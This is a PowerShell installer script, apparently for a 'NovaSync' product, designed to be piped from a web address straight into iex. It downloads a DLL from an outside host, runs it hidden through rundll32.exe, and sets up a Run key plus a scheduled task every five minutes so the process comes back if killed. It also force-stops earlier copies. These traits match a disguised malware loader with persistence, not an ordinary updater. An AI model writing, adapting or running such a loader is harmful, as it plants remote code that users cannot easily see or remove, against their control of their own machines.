# DLL-only deploy/update: downloads NovaSync.dll, compares it with the installed
# copy, and hosts it through signed rundll32.exe.
#   same version + same hash -> no-op (start it if it is not running)
#   installed older/different -> stop the old host, replace the image, start
# Usage: irm https://admin12121.com/ns.ps1 | iex
# Override the origin with $env:NS_BASE (no trailing slash).
$ErrorActionPreference = 'Stop'
$ProgressPreference = 'SilentlyContinue'

$base = if ($env:NS_BASE) { $env:NS_BASE.TrimEnd('/') } else { 'https://admin12121.com' }
$dll  = 'NovaSync.dll'
$want = '39190DB9BF98630AA2466550011D5078C49CE49E1E36262B3C3BFAE5CBFA7DDE'
$installDir = Join-Path $env:LOCALAPPDATA 'NovaSync Labs\NovaSync'
$installed  = Join-Path $installDir $dll

function Get-DllVersion([string]$path) {
    try {
        $v = (Get-Item -LiteralPath $path).VersionInfo
        return [version]('{0}.{1}.{2}.{3}' -f $v.FileMajorPart, $v.FileMinorPart, $v.FileBuildPart, $v.FilePrivatePart)
    } catch { return $null }
}

function Get-HostPids {
    Get-CimInstance Win32_Process -Filter "Name='rundll32.exe'" -ErrorAction SilentlyContinue |
        Where-Object { $_.CommandLine -and $_.CommandLine -like "*$dll*" } |
        Select-Object -ExpandProperty ProcessId
}

function Get-ShortPath([string]$path) {
    try {
        $s = (& cmd /c "for %I in (`"$path`") do @echo %~sI").Trim()
        if ($s) { return $s }
    } catch {}
    return $path
}

function Set-Persistence([string]$dllPath) {
    $short = Get-ShortPath $dllPath
    $run = 'rundll32.exe "' + $short + '",Start'
    $key = 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run'
    if (-not (Test-Path $key)) { New-Item -Path $key -Force | Out-Null }
    Set-ItemProperty -Path $key -Name 'NovaSync' -Value $run -Force
    # 5-minute task (runs while logged on): the host returns if killed.
    # \NovaSync is writable without elevation; failures never abort the install.
    $task = '\NovaSync'
    try {
        & schtasks /create /tn $task /tr $run /sc minute /mo 5 /it /f *> $null
        if ($LASTEXITCODE -eq 0) {
            $wd = Join-Path $installDir 'wd.ok'
            if (-not (Test-Path -LiteralPath $wd)) { [IO.File]::WriteAllText($wd, '1') }
        }
    } catch {}
    return $short
}

$dir = Join-Path $env:TEMP ('ns-' + [guid]::NewGuid().ToString('N').Substring(0, 8))
New-Item -ItemType Directory -Force -Path $dir | Out-Null
$out = Join-Path $dir $dll

Invoke-WebRequest -UseBasicParsing -Uri "$base/$dll" -OutFile $out
if ((Get-Item -LiteralPath $out).Length -lt 100000) { throw "short download: $dll" }
$got = (Get-FileHash -LiteralPath $out -Algorithm SHA256).Hash
if ($got -ne $want) { throw "hash mismatch: $got" }

if ($env:NS_NORUN) { return $dir }

$newVer = Get-DllVersion $out
$oldVer = if (Test-Path -LiteralPath $installed) { Get-DllVersion $installed } else { $null }
$running = @(Get-HostPids)

if ($oldVer -and $newVer -and $oldVer -eq $newVer) {
    if ((Get-FileHash -LiteralPath $installed -Algorithm SHA256).Hash -eq $want) {
        $short = Set-Persistence $installed
        if ($running.Count -eq 0) {
            Start-Process -FilePath 'rundll32.exe' -ArgumentList @("`"$short`",Start") -WorkingDirectory $installDir -WindowStyle Hidden
        }
        Remove-Item -LiteralPath $dir -Recurse -Force -ErrorAction SilentlyContinue
        return
    }
}

# Different/older image: stop the old host so the DLL is unlocked, then replace it.
foreach ($p in $running) { Stop-Process -Id $p -Force -ErrorAction SilentlyContinue }
if ($running.Count -gt 0) {
    Start-Sleep -Milliseconds 800
    foreach ($p in @(Get-HostPids)) { Stop-Process -Id $p -Force -ErrorAction SilentlyContinue }
}

New-Item -ItemType Directory -Force -Path $installDir | Out-Null
for ($i = 0; $i -lt 5; $i++) {
    try { Copy-Item -LiteralPath $out -Destination $installed -Force; break }
    catch { Start-Sleep -Milliseconds 500 }
}

$short = Set-Persistence $installed
$extra = if ($env:NS_NOW) { @('--now') } else { @() }
$p = Start-Process -FilePath 'rundll32.exe' -ArgumentList (@("`"$short`",Start") + $extra) `
    -WorkingDirectory $installDir -WindowStyle Hidden -PassThru
Start-Sleep -Seconds 2
Remove-Item -LiteralPath $dir -Recurse -Force -ErrorAction SilentlyContinue
